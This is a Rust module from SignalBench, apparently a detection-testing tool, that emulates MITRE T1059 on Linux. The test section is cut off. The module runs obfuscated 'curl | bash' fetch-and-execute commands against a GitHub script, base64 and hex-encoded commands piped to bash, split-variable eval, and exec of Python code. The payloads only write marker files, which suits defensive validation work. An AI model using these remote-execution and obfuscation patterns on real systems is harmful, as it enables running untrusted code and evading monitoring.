// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

// SIGNALBENCH - Command and Scripting Interpreter Techniques
// Command and Scripting Interpreter techniques (T1059)
//
// This module implements advanced command and script execution techniques
// Developed by Simon Sigre (simon@gocortex.io)
// Part of the GoCortex.io platform for security testing and validation

use crate::config::TechniqueConfig;
use crate::techniques::{
    AttackTechnique, CleanupFuture, ExecuteFuture, Matrix, SimulationResult, Technique, TechniqueParameter,
};
use async_trait::async_trait;
use base64::Engine;
use log::info;
use std::io::Write;
use crate::utils::bounded::Command;
use crate::utils::run_files::{head, param, remove_artifacts, RunFiles};

const DEFAULT_DIR: &str = "/tmp/signalbench_cmd_exec";
const DEFAULT_LOG: &str = "/tmp/signalbench_cmd_log.txt";
const PAYLOAD_TYPES: [&str; 4] = ["bash", "python", "perl", "encoded"];

/// test-script.py beside the script `download_url` names: the same scheme,
/// host and directory (it was `main/test-script.py`, which curl reads as a
/// host called "main" on the target's own network -- run as root).
fn python_url(download_url: &str) -> String {
    let url = download_url.split(['?', '#']).next().unwrap_or(download_url);
    let path = url.find("://").map_or(0, |at| at + 3);
    let base = url[path..].rfind('/').map_or(url, |at| &url[..path + at]);
    format!("{base}/test-script.py")
}

/// Whether one step's command did its work: exit 0 and, where it writes a
/// marker file, the file is there (`echo .. | xxd | bash` exits 0 without
/// xxd).  Else why not.
fn step_ran(output: &std::io::Result<std::process::Output>, marker: Option<&str>) -> Result<(), String> {
    match output {
        Err(e) => Err(e.to_string()),
        Ok(o) if !o.status.success() => {
            let stderr = String::from_utf8_lossy(&o.stderr);
            let why = stderr.lines().map(str::trim).find(|l| !l.is_empty()).unwrap_or("no message");
            Err(format!("exit {}: {}", o.status.code().unwrap_or(-1), head(why, 120)))
        }
        Ok(_) => match marker {
            Some(m) if !std::path::Path::new(m).exists() => Err("exit 0, but it did nothing".to_string()),
            _ => Ok(()),
        },
    }
}

/// The steps of a run: each with why it did not work, if it did not.
#[derive(Default)]
struct Steps(Vec<(&'static str, Result<(), String>)>);

impl Steps {
    fn add(&mut self, step: &'static str, ran: Result<(), String>) {
        self.0.push((step, ran));
    }

    /// `curl | bash` exits 0 when curl gets nothing: the download that
    /// follows it, of the same URL, tells.
    fn nothing_downloaded(&mut self, why: &str) {
        for (_, ran) in &mut self.0 {
            if ran.is_ok() {
                *ran = Err(why.to_string());
            }
        }
    }

    /// The run's result: a success only when every step ran, partial when
    /// some did (with its default parameters the technique ran one of its
    /// three and said "completed").
    fn outcome(&self, payload_type: &str, where_to_look: &str) -> (bool, String) {
        let total = self.0.len();
        let failed: Vec<String> = self
            .0
            .iter()
            .filter_map(|(step, ran)| ran.as_ref().err().map(|why| format!("{step} ({why})")))
            .collect();
        let ran = total - failed.len();
        if failed.is_empty() {
            return (true, format!("Command and scripting interpreter ({payload_type}) test completed. {where_to_look}"));
        }
        let state = if ran == 0 { "" } else { "[PARTIAL] " };
        (
            ran > 0,
            format!(
                "{state}Command and scripting interpreter ({payload_type}): {ran} of {total} steps ran. Did not: {}. {where_to_look}",
                failed.join("; ")
            ),
        )
    }
}

// ======================================
// T1059 - Advanced Command and Scripting Interpreter
// ======================================
pub struct AdvancedCommandExecution {}

#[async_trait]
impl AttackTechnique for AdvancedCommandExecution {
    fn info(&self) -> Technique {
        Technique {
            id: "T1059".to_string(),
            name: "Advanced Command and Scripting Interpreter".to_string(),
            description: "Executes malicious commands with various obfuscation and evasion techniques".to_string(),
            category: "EXECUTION".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "payload_type".to_string(),
                    description: "Type of payload to execute (bash, python, perl, encoded)".to_string(),
                    required: false,
                    default: Some("bash".to_string()),
                },
                TechniqueParameter {
                    name: "download_url".to_string(),
                    description: "URL to download and execute payloads from".to_string(),
                    required: false,
                    default: Some("https://raw.githubusercontent.com/simonsigre/gocortex/refs/heads/main/test-script.sh".to_string()),
                },
                TechniqueParameter {
                    name: "output_dir".to_string(),
                    description: "Directory for the scripts and marker files. Default: a new private directory, /tmp/signalbench_cmd_exec_<random>. A directory you name is created (0700), or, if it exists, must be yours and not writable by anyone else".to_string(),
                    required: false,
                    default: Some(DEFAULT_DIR.to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save execution log".to_string(),
                    required: false,
                    default: Some(DEFAULT_LOG.to_string()),
                },
                TechniqueParameter {
                    name: "use_obfuscation".to_string(),
                    description: "Whether to use command obfuscation techniques".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
            ],
            detection: "Process monitoring can detect suspicious command execution and script interpreters".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();

            // Get parameters from config or use defaults
            let payload_type = config
                .parameters
                .get("payload_type")
                .unwrap_or(&"bash".to_string())
                .clone()
                .to_lowercase();

            // Before anything is made, and in a dry run too
            let unsupported = || {
                format!("Unsupported payload type '{payload_type}' (supported: {})", PAYLOAD_TYPES.join(", "))
            };
            if !PAYLOAD_TYPES.contains(&payload_type.as_str()) {
                return Err(unsupported());
            }

            let download_url = config
                .parameters
                .get("download_url")
                .unwrap_or(&"https://raw.githubusercontent.com/simonsigre/gocortex/refs/heads/main/test-script.sh".to_string())
                .clone();

            crate::techniques::refuse_sinkhole_ssh_url(&download_url).await?;

            let requested_dir = param(config, "output_dir");
            let requested_log = param(config, "log_file");

            let use_obfuscation = config
                .parameters
                .get("use_obfuscation")
                .unwrap_or(&"true".to_string())
                .clone()
                .to_lowercase()
                == "true";

            if dry_run {
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: format!("Would execute {payload_type} payload with download from {download_url}, obfuscation: {use_obfuscation}"),
                    artifacts: vec![requested_log.unwrap_or_else(|| DEFAULT_LOG.to_string())],
                    cleanup_required: true,
                });
            }

            // A private directory of this run's own (rc safety S5: a
            // /tmp/signalbench_cmd_exec another user had made was used, and
            // the script in it run as root).  The scripts, and the marker
            // files the payloads write, are all in it.
            let mut run = RunFiles::new();
            let output_dir = run.dir(requested_dir.as_deref(), DEFAULT_DIR)?;
            let (log_file, mut log_file_handle) = run.log(requested_log.as_deref(), DEFAULT_LOG)?;
            let mut steps = Steps::default();

            // Write header
            writeln!(
                log_file_handle,
                "# SignalBench Advanced Command and Scripting Interpreter"
            )
            .unwrap();
            writeln!(log_file_handle, "# MITRE ATT&CK Technique: T1059").unwrap();
            writeln!(log_file_handle, "# Payload Type: {payload_type}").unwrap();
            writeln!(log_file_handle, "# Download URL: {download_url}").unwrap();
            writeln!(log_file_handle, "# Output Directory: {output_dir}").unwrap();
            writeln!(log_file_handle, "# Use Obfuscation: {use_obfuscation}").unwrap();
            writeln!(log_file_handle, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(
                log_file_handle,
                "# --------------------------------------------------------"
            )
            .unwrap();

            // Different execution paths based on payload type
            match payload_type.as_str() {
                "bash" => {
                    writeln!(log_file_handle, "\n## Executing Bash Payload").unwrap();

                    // Create a test script filename
                    let script_file = run.claim(&format!("{output_dir}/test_script.sh"))?;

                    // 1. First approach: Direct download and execution
                    writeln!(
                        log_file_handle,
                        "\n1. Direct download and execution (curl | bash)"
                    )
                    .unwrap();

                    // -f: an HTTP error page is not piped into bash
                    let curl_pipe_bash_cmd = if use_obfuscation {
                        // Obfuscated version
                        format!("c\"u\"r\"l -s -f {download_url} | b\"a\"s\"h")
                    } else {
                        // Clear version
                        format!("curl -s -f {download_url} | bash")
                    };

                    writeln!(log_file_handle, "Executing: {curl_pipe_bash_cmd}").unwrap();

                    let curl_bash_output = Command::new("bash")
                        .arg("-c")
                        .arg(&curl_pipe_bash_cmd)
                        .output()
                        .await;

                    steps.add("curl | bash", step_ran(&curl_bash_output, None));
                    match curl_bash_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Exit Code: {exit_code}").unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Execution Error: {e}").unwrap();
                        }
                    }

                    // 2. Second approach: Download to file then execute
                    writeln!(log_file_handle, "\n2. Download to file then execute").unwrap();

                    // Download script
                    let download_cmd = format!("curl -s -f -o {script_file} {download_url}");
                    writeln!(log_file_handle, "Downloading: {download_cmd}").unwrap();

                    let download_output = Command::new("bash")
                        .arg("-c")
                        .arg(&download_cmd)
                        .output()
                        .await;

                    if let Err(e) = step_ran(&download_output, None) {
                        steps.nothing_downloaded("nothing was downloaded");
                        steps.add("downloaded script", Err(format!("download: {e}")));
                    }
                    match download_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            writeln!(log_file_handle, "Download Exit Code: {exit_code}").unwrap();

                            if exit_code == 0 {
                                // Make executable
                                let chmod_cmd = format!("chmod +x {script_file}");
                                let _ = Command::new("bash")
                                    .arg("-c")
                                    .arg(&chmod_cmd)
                                    .output()
                                    .await;

                                // Execute with bash directly
                                let exec_cmd = if use_obfuscation {
                                    // Obfuscated version - using variable expansion
                                    format!(
                                        "SCRIPT_PATH={script_file}; b\"a\"s\"h \"$SCRIPT_PATH\""
                                    )
                                } else {
                                    // Clear version
                                    format!("bash {script_file}")
                                };

                                writeln!(log_file_handle, "Executing: {exec_cmd}").unwrap();

                                let exec_output =
                                    Command::new("bash").arg("-c").arg(&exec_cmd).output().await;

                                steps.add("downloaded script", step_ran(&exec_output, None));
                                match exec_output {
                                    Ok(output) => {
                                        let exit_code = output.status.code().unwrap_or(-1);
                                        let stdout = String::from_utf8_lossy(&output.stdout);
                                        let stderr = String::from_utf8_lossy(&output.stderr);

                                        writeln!(
                                            log_file_handle,
                                            "Execution Exit Code: {exit_code}"
                                        )
                                        .unwrap();
                                        if !stdout.is_empty() {
                                            writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                                        }
                                        if !stderr.is_empty() {
                                            writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                                        }
                                    }
                                    Err(e) => {
                                        writeln!(log_file_handle, "Execution Error: {e}").unwrap();
                                    }
                                }
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Download Error: {e}").unwrap();
                        }
                    }

                    // 3. Third approach: Base64 encoded execution
                    writeln!(log_file_handle, "\n3. Base64 encoded command execution").unwrap();

                    // Simple test command
                    let marker = run.claim(&format!("{output_dir}/signalbench_test_b64_exec"))?;
                    let test_command = format!("echo \"SignalBench Base64 Command Execution Test\" > {marker}");
                    let base64_command =
                        base64::engine::general_purpose::STANDARD.encode(&test_command);

                    let base64_exec_cmd = format!("echo {base64_command} | base64 -d | bash");
                    writeln!(log_file_handle, "Base64 Command: {base64_exec_cmd}").unwrap();

                    let base64_output = Command::new("bash")
                        .arg("-c")
                        .arg(&base64_exec_cmd)
                        .output()
                        .await;

                    steps.add("base64 | bash", step_ran(&base64_output, Some(&marker)));
                    match base64_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Base64 Execution Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Base64 Execution Error: {e}").unwrap();
                        }
                    }
                }
                "python" => {
                    writeln!(log_file_handle, "\n## Executing Python Payload").unwrap();

                    // Create a test Python script filename
                    let script_file = run.claim(&format!("{output_dir}/test_script.py"))?;

                    // 1. First approach: Direct Python execution
                    writeln!(
                        log_file_handle,
                        "\n1. Direct Python code execution with exec()"
                    )
                    .unwrap();

                    // Simple Python code that creates a file
                    let marker =
                        run.claim(&format!("{output_dir}/signalbench_python_exec_test.txt"))?;
                    let python_code = r#"
import getpass
import platform
import socket

# Create test file
with open('@MARKER@', 'w') as f:
    f.write('SignalBench Python Execution Test\n')
    f.write(f'Hostname: {socket.gethostname()}\n')
    f.write(f'Platform: {platform.platform()}\n')
    f.write(f'Python: {platform.python_version()}\n')
    f.write(f'Current user: {getpass.getuser()}\n')
"#
                    .replace("@MARKER@", &marker);

                    let python_exec_cmd = if use_obfuscation {
                        // Obfuscated version using eval/exec
                        format!(
                            "python3 -I -c \"exec('{}')\"",
                            python_code.replace("\n", "\\n").replace("'", "\\'")
                        )
                    } else {
                        // Write to file and execute
                        format!("cat > {script_file} << 'EOF'\n{python_code}\nEOF\npython3 -I {script_file}")
                    };

                    writeln!(
                        log_file_handle,
                        "Executing Python: {}",
                        head(&python_exec_cmd, 100)
                    )
                    .unwrap();

                    let python_output = Command::new("bash")
                        .arg("-c")
                        .arg(&python_exec_cmd)
                        .output()
                        .await;

                    steps.add("Python code", step_ran(&python_output, Some(&marker)));
                    match python_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Python Execution Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Python Execution Error: {e}").unwrap();
                        }
                    }

                    // 2. Second approach: Download and execute Python script
                    writeln!(log_file_handle, "\n2. Download and execute Python script").unwrap();

                    // Download script
                    let python_url = python_url(&download_url);
                    let download_cmd = format!("curl -s -f -o {script_file} {python_url}");
                    writeln!(log_file_handle, "Downloading: {download_cmd}").unwrap();

                    let download_output = Command::new("bash")
                        .arg("-c")
                        .arg(&download_cmd)
                        .output()
                        .await;

                    if let Err(e) = step_ran(&download_output, None) {
                        steps.add("downloaded Python script", Err(format!("download: {e}")));
                    }
                    match download_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            writeln!(log_file_handle, "Download Exit Code: {exit_code}").unwrap();

                            if exit_code == 0 {
                                // Execute the Python script
                                let exec_cmd = if use_obfuscation {
                                    // Obfuscated - quoted interpreter name
                                    // (-I: python -m would import from the
                                    // working directory)
                                    format!("p\"y\"t\"h\"o\"n3 -I {script_file}")
                                } else {
                                    // Direct execution
                                    format!("python3 -I {script_file}")
                                };

                                writeln!(log_file_handle, "Executing: {exec_cmd}").unwrap();

                                let exec_output =
                                    Command::new("bash").arg("-c").arg(&exec_cmd).output().await;

                                steps.add("downloaded Python script", step_ran(&exec_output, None));
                                match exec_output {
                                    Ok(output) => {
                                        let exit_code = output.status.code().unwrap_or(-1);
                                        let stdout = String::from_utf8_lossy(&output.stdout);
                                        let stderr = String::from_utf8_lossy(&output.stderr);

                                        writeln!(
                                            log_file_handle,
                                            "Python Script Execution Exit Code: {exit_code}"
                                        )
                                        .unwrap();
                                        if !stdout.is_empty() {
                                            writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                                        }
                                        if !stderr.is_empty() {
                                            writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                                        }
                                    }
                                    Err(e) => {
                                        writeln!(
                                            log_file_handle,
                                            "Python Script Execution Error: {e}"
                                        )
                                        .unwrap();
                                    }
                                }
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Download Error: {e}").unwrap();
                        }
                    }
                }
                "encoded" => {
                    writeln!(log_file_handle, "\n## Executing Encoded Commands").unwrap();

                    // 1. Base64 encoded command
                    writeln!(log_file_handle, "\n1. Base64 encoded command").unwrap();

                    // Create a simple command and encode it
                    let marker = run.claim(&format!("{output_dir}/signalbench_test_encoded_exec.txt"))?;
                    let test_command = format!("echo \"SignalBench Base64 Command Execution Test\" > {marker}");
                    let base64_command =
                        base64::engine::general_purpose::STANDARD.encode(&test_command);

                    let base64_exec_cmd = format!("echo {base64_command} | base64 -d | bash");
                    writeln!(log_file_handle, "Base64 Command: {base64_exec_cmd}").unwrap();

                    let base64_output = Command::new("bash")
                        .arg("-c")
                        .arg(&base64_exec_cmd)
                        .output()
                        .await;

                    steps.add("base64 | bash", step_ran(&base64_output, Some(&marker)));
                    match base64_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Base64 Execution Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Base64 Execution Error: {e}").unwrap();
                        }
                    }

                    // 2. Hex encoded command
                    writeln!(log_file_handle, "\n2. Hex encoded command").unwrap();

                    // Create a simple command and encode it
                    let marker = run.claim(&format!("{output_dir}/signalbench_test_hex_exec.txt"))?;
                    let test_command = format!("echo \"SignalBench Hex Command Execution Test\" > {marker}");
                    let hex_command = hex::encode(&test_command);

                    let hex_exec_cmd = format!("echo {hex_command} | xxd -r -p | bash");
                    writeln!(log_file_handle, "Hex Command: {hex_exec_cmd}").unwrap();

                    let hex_output = Command::new("bash")
                        .arg("-c")
                        .arg(&hex_exec_cmd)
                        .output()
                        .await;

                    steps.add("hex | bash", step_ran(&hex_output, Some(&marker)));
                    match hex_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Hex Execution Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Hex Execution Error: {e}").unwrap();
                        }
                    }

                    // 3. Using environment variables to hide command
                    writeln!(
                        log_file_handle,
                        "\n3. Environment variable command obfuscation"
                    )
                    .unwrap();

                    let marker = run.claim(&format!("{output_dir}/signalbench_test_env_exec.txt"))?;
                    let env_exec_cmd = r#"
CMD_PART1="ec"
CMD_PART2="ho"
CMD_PART3=" Snel"
CMD_PART4="len En"
CMD_PART5="v Command"
CMD_PART6=" Test > @MARKER@"
eval "${CMD_PART1}${CMD_PART2}${CMD_PART3}${CMD_PART4}${CMD_PART5}${CMD_PART6}"
"#
                    .replace("@MARKER@", &marker);

                    writeln!(
                        log_file_handle,
                        "Env Var Command: {}",
                        env_exec_cmd.replace("\n", " ")
                    )
                    .unwrap();

                    let env_output = Command::new("bash")
                        .arg("-c")
                        .arg(&env_exec_cmd)
                        .output()
                        .await;

                    steps.add("eval of variables", step_ran(&env_output, Some(&marker)));
                    match env_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Env Var Execution Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Env Var Execution Error: {e}").unwrap();
                        }
                    }
                }
                "perl" => {
                    writeln!(log_file_handle, "\n## Executing Perl Payload").unwrap();

                    // Create a test Perl script filename
                    let script_file = run.claim(&format!("{output_dir}/test_script.pl"))?;

                    // Create a simple Perl script
                    let marker =
                        run.claim(&format!("{output_dir}/signalbench_perl_exec_test.txt"))?;
                    let perl_code = r#"
#!/usr/bin/perl
use strict;
use warnings;

# Create a test file
open(my $fh, '>', '@MARKER@') or die "Cannot open file: $!";
print $fh "SignalBench Perl Execution Test\n";
print $fh "Current time: " . localtime() . "\n";
print $fh "Hostname: " . `hostname` . "\n";
print $fh "Current user: " . `whoami` . "\n";
close $fh;

# Print confirmation
print "Perl script executed successfully\n";
"#
                    .replace("@MARKER@", &marker);

                    // Write Perl script to file
                    if let Err(e) = run.script(&script_file, &perl_code) {
                        writeln!(log_file_handle, "Failed to write Perl script: {e}").unwrap();
                        steps.add("Perl script", Err(e));
                    } else {
                        // Make executable
                        let chmod_cmd = format!("chmod +x {script_file}");
                        let _ = Command::new("bash")
                            .arg("-c")
                            .arg(&chmod_cmd)
                            .output()
                            .await;

                        // Execute Perl script
                        let exec_cmd = if use_obfuscation {
                            // Obfuscated - using perl -e
                            format!("p\"e\"r\"l -e 'do \"{script_file}\"'")
                        } else {
                            // Direct execution
                            format!("perl {script_file}")
                        };

                        writeln!(log_file_handle, "Executing Perl: {exec_cmd}").unwrap();

                        let perl_output =
                            Command::new("bash").arg("-c").arg(&exec_cmd).output().await;

                        steps.add("Perl script", step_ran(&perl_output, Some(&marker)));
                        match perl_output {
                            Ok(output) => {
                                let exit_code = output.status.code().unwrap_or(-1);
                                let stdout = String::from_utf8_lossy(&output.stdout);
                                let stderr = String::from_utf8_lossy(&output.stderr);

                                writeln!(log_file_handle, "Perl Execution Exit Code: {exit_code}")
                                    .unwrap();
                                if !stdout.is_empty() {
                                    writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                                }
                                if !stderr.is_empty() {
                                    writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                                }
                            }
                            Err(e) => {
                                writeln!(log_file_handle, "Perl Execution Error: {e}").unwrap();
                            }
                        }
                    }

                    // Also try perl one-liner for direct command execution
                    writeln!(log_file_handle, "\nPerl One-Liner Execution").unwrap();

                    let marker = run.claim(&format!("{output_dir}/signalbench_perl_oneliner.txt"))?;
                    let perl_oneliner = format!(
                        r#"perl -e 'system("echo \"SignalBench Perl One-Liner Test\" > {marker}");'"#
                    );

                    writeln!(log_file_handle, "Executing: {perl_oneliner}").unwrap();

                    let oneliner_output = Command::new("bash")
                        .arg("-c")
                        .arg(&perl_oneliner)
                        .output()
                        .await;

                    steps.add("Perl one-liner", step_ran(&oneliner_output, Some(&marker)));
                    match oneliner_output {
                        Ok(output) => {
                            let exit_code = output.status.code().unwrap_or(-1);
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let stderr = String::from_utf8_lossy(&output.stderr);

                            writeln!(log_file_handle, "Perl One-Liner Exit Code: {exit_code}")
                                .unwrap();
                            if !stdout.is_empty() {
                                writeln!(log_file_handle, "STDOUT: {stdout}").unwrap();
                            }
                            if !stderr.is_empty() {
                                writeln!(log_file_handle, "STDERR: {stderr}").unwrap();
                            }
                        }
                        Err(e) => {
                            writeln!(log_file_handle, "Perl One-Liner Error: {e}").unwrap();
                        }
                    }
                }
                _ => return Err(unsupported()),
            }

            // Close log file
            drop(log_file_handle);

            info!("Command and scripting interpreter test complete, logs saved to {log_file}");

            let (success, message) =
                steps.outcome(&payload_type, &format!("Files: {output_dir}, Logs: {log_file}"));
            Ok(SimulationResult {
                technique_id: technique_info.id,
                success,
                message,
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            remove_artifacts(artifacts)
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;
    use std::os::unix::fs::PermissionsExt;

    fn config(pairs: &[(&str, &str)]) -> TechniqueConfig {
        TechniqueConfig {
            parameters: pairs
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect::<HashMap<_, _>>(),
            ..Default::default()
        }
    }

    /// rc safety S5: a /tmp/signalbench_cmd_exec another user had made was
    /// used, and test_script.sh in it run by bash as root.
    #[tokio::test]
    async fn the_script_runs_from_this_runs_own_directory() {
        let temp = tempfile::tempdir().unwrap();
        let ran = temp.path().join("ran");
        let script = temp.path().join("payload.sh");
        std::fs::write(&script, format!("echo \"$0\" >> {}\n", ran.display())).unwrap();
        let url = format!("file://{}", script.display());
        let log = temp.path().join("cmd.log");
        let shared = temp.path().join("shared");
        std::fs::create_dir(&shared).unwrap();
        std::fs::set_permissions(&shared, std::fs::Permissions::from_mode(0o777)).unwrap();
        let mut pairs = vec![
            ("download_url", url.as_str()),
            ("use_obfuscation", "false"),
            ("log_file", log.to_str().unwrap()),
            ("output_dir", shared.to_str().unwrap()),
        ];
        let t = AdvancedCommandExecution {};
        let e = t.execute(&config(&pairs), false).await.unwrap_err();
        assert!(e.contains("directory refused"), "{e}");
        assert!(!ran.exists());
        pairs.pop();
        let r = t.execute(&config(&pairs), false).await.unwrap();
        let text = std::fs::read_to_string(&ran).unwrap();
        // once piped into bash, once from the file
        let from_file = text.lines().find(|l| l.contains('/')).unwrap_or_else(|| panic!("{text}"));
        assert!(from_file.starts_with(&format!("{DEFAULT_DIR}_")), "{from_file}");
        let dir = std::path::Path::new(from_file).parent().unwrap();
        assert_eq!(std::fs::metadata(dir).unwrap().permissions().mode() & 0o777, 0o700);
        assert!(dir.join("signalbench_test_b64_exec").exists());
        assert_eq!(std::fs::metadata(&log).unwrap().permissions().mode() & 0o777, 0o600);
        t.cleanup(&r.artifacts).await.unwrap();
        assert!(!dir.exists() && !log.exists());
    }

    #[tokio::test]
    async fn a_failed_download_is_not_executed() {
        let temp = tempfile::tempdir().unwrap();
        let log = temp.path().join("cmd.log");
        let c = config(&[
            ("download_url", "file:///nonexistent/signalbench.sh"),
            ("log_file", log.to_str().unwrap()),
        ]);
        let t = AdvancedCommandExecution {};
        let r = t.execute(&c, false).await.unwrap();
        let text = std::fs::read_to_string(&log).unwrap();
        assert!(text.contains("Download Exit Code: 37"), "{text}");
        assert!(!text.contains("Execution Exit Code: 0\nSTDOUT"), "{text}");
        t.cleanup(&r.artifacts).await.unwrap();
    }

    /// test-script.py came from http://main/, a host whoever can name one
    /// on the target's network chooses, and root ran it.
    #[test]
    fn the_python_script_comes_from_beside_the_named_one() {
        let info = AdvancedCommandExecution {}.info();
        let default = info.parameters.iter().find(|p| p.name == "download_url").unwrap().default.clone().unwrap();
        for (url, python) in [
            (default.as_str(), "https://raw.githubusercontent.com/simonsigre/gocortex/refs/heads/main/test-script.py"),
            ("https://repo.corp/tools/payload.sh", "https://repo.corp/tools/test-script.py"),
            ("https://repo.corp/payload.sh?v=a/b", "https://repo.corp/test-script.py"),
            ("https://repo.corp", "https://repo.corp/test-script.py"),
            ("file:///srv/x.sh", "file:///srv/test-script.py"),
        ] {
            assert_eq!(python_url(url), python, "{url}");
        }
    }

    /// The download runs, from the directory the URL names.
    #[tokio::test]
    async fn the_downloaded_python_script_is_the_one_run() {
        let temp = tempfile::tempdir().unwrap();
        let ran = temp.path().join("ran");
        std::fs::write(temp.path().join("test-script.py"), format!("open({:?}, 'w').write('yes')\n", ran.display().to_string())).unwrap();
        let url = format!("file://{}/payload.sh", temp.path().display());
        let c = config(&[
            ("payload_type", "python"),
            ("use_obfuscation", "false"),
            ("download_url", &url),
            ("log_file", temp.path().join("log").to_str().unwrap()),
        ]);
        let t = AdvancedCommandExecution {};
        let r = t.execute(&c, false).await.unwrap();
        assert_eq!(std::fs::read_to_string(&ran).unwrap(), "yes");
        assert!(r.success && r.message.contains("test completed"), "{}", r.message);
        t.cleanup(&r.artifacts).await.unwrap();
    }

    /// With the default parameters bash reads each obfuscated line as the
    /// name of one command: exit 127, reported as "completed".
    #[tokio::test]
    async fn steps_that_did_not_run_are_not_called_completed() {
        let temp = tempfile::tempdir().unwrap();
        let script = temp.path().join("payload.sh");
        std::fs::write(&script, "true\n").unwrap();
        let good = format!("file://{}", script.display());
        let t = AdvancedCommandExecution {};
        for (n, obfuscated, url, state, said) in [
            (0, "true", good.as_str(), "[PARTIAL] ", "1 of 3 steps ran. Did not: curl | bash (exit 127"),
            (1, "false", good.as_str(), "Command", "test completed"),
            // curl | bash exits 0 when curl got nothing
            (2, "false", "file:///nonexistent/x.sh", "[PARTIAL] ", "1 of 3 steps ran. Did not: curl | bash (nothing was downloaded); downloaded script (download: exit 37"),
        ] {
            let log = temp.path().join(format!("log{n}"));
            let c = config(&[("use_obfuscation", obfuscated), ("download_url", url), ("log_file", log.to_str().unwrap())]);
            let r = t.execute(&c, false).await.unwrap();
            assert!(r.success && r.message.starts_with(state) && r.message.contains(said), "{n}: {}", r.message);
            t.cleanup(&r.artifacts).await.unwrap();
        }
        let mut none = Steps::default();
        none.add("Python code", Err("exit 1: SyntaxError".into()));
        let (ok, m) = none.outcome("python", "Logs: /x");
        assert!(!ok && m.contains("0 of 1 steps ran"), "{m}");
        // an unknown payload: an error, with nothing made
        let log = temp.path().join("never");
        let c = config(&[("payload_type", "ruby"), ("log_file", log.to_str().unwrap())]);
        assert!(t.execute(&c, false).await.unwrap_err().contains("Unsupported payload type 'ruby'"));
        assert!(!log.exists());
    }

    /// The python and perl payloads still write their marker files.
    #[tokio::test]
    async fn the_other_payloads_write_into_the_runs_directory() {
        for (payload, marker) in [
            ("perl", "signalbench_perl_oneliner.txt"),
